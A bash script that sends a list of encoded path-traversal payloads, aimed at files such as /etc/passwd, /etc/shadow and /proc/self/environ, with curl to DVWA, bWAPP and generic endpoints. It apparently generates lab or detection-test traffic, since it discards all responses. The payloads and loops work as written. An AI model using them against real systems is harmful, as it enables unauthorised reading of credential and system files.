#!/usr/bin/env bash
# Path traversal / directory traversal attacks
TARGET="${1:-192.0.2.141}"

PAYLOADS=(
    "../../../../etc/passwd"
    "..%2F..%2F..%2Fetc%2Fpasswd"
    "....//....//....//etc/passwd"
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
    "..%252F..%252F..%252Fetc%252Fpasswd"
    "..%c0%af..%c0%af..%c0%afetc/passwd"
    "../../../../proc/self/environ"
    "../../../../etc/shadow"
    "../../../../windows/win.ini"
    "..\\..\\..\\..\\windows\\win.ini"
)

echo "[TRAV] Path traversal → $TARGET"

# DVWA file inclusion
for p in "${PAYLOADS[@]}"; do
    curl -sf --connect-timeout 3 --max-time 5 \
         "http://${TARGET}:8081/dvwa/vulnerabilities/fi/?page=${p}" \
         -o /dev/null 2>/dev/null || true
done

# bWAPP path traversal
for p in "${PAYLOADS[@]}"; do
    curl -sf --connect-timeout 3 --max-time 5 \
         "http://${TARGET}:8082/bWAPP/directory-traversal-1.php?page=${p}" \
         -o /dev/null 2>/dev/null || true
    curl -sf --connect-timeout 3 --max-time 5 \
         "http://${TARGET}:8082/bWAPP/rlfi.php?language=${p}&action=go" \
         -o /dev/null 2>/dev/null || true
done

# Generic endpoint fuzzing
for port in 8081 8082 8083; do
    for p in "${PAYLOADS[@]}"; do
        curl -sf --connect-timeout 2 --max-time 4 \
             "http://${TARGET}:${port}/download?file=${p}" \
             -o /dev/null 2>/dev/null || true
        curl -sf --connect-timeout 2 --max-time 4 \
             "http://${TARGET}:${port}/static/${p}" \
             -o /dev/null 2>/dev/null || true
    done
done

echo "[TRAV] Done"
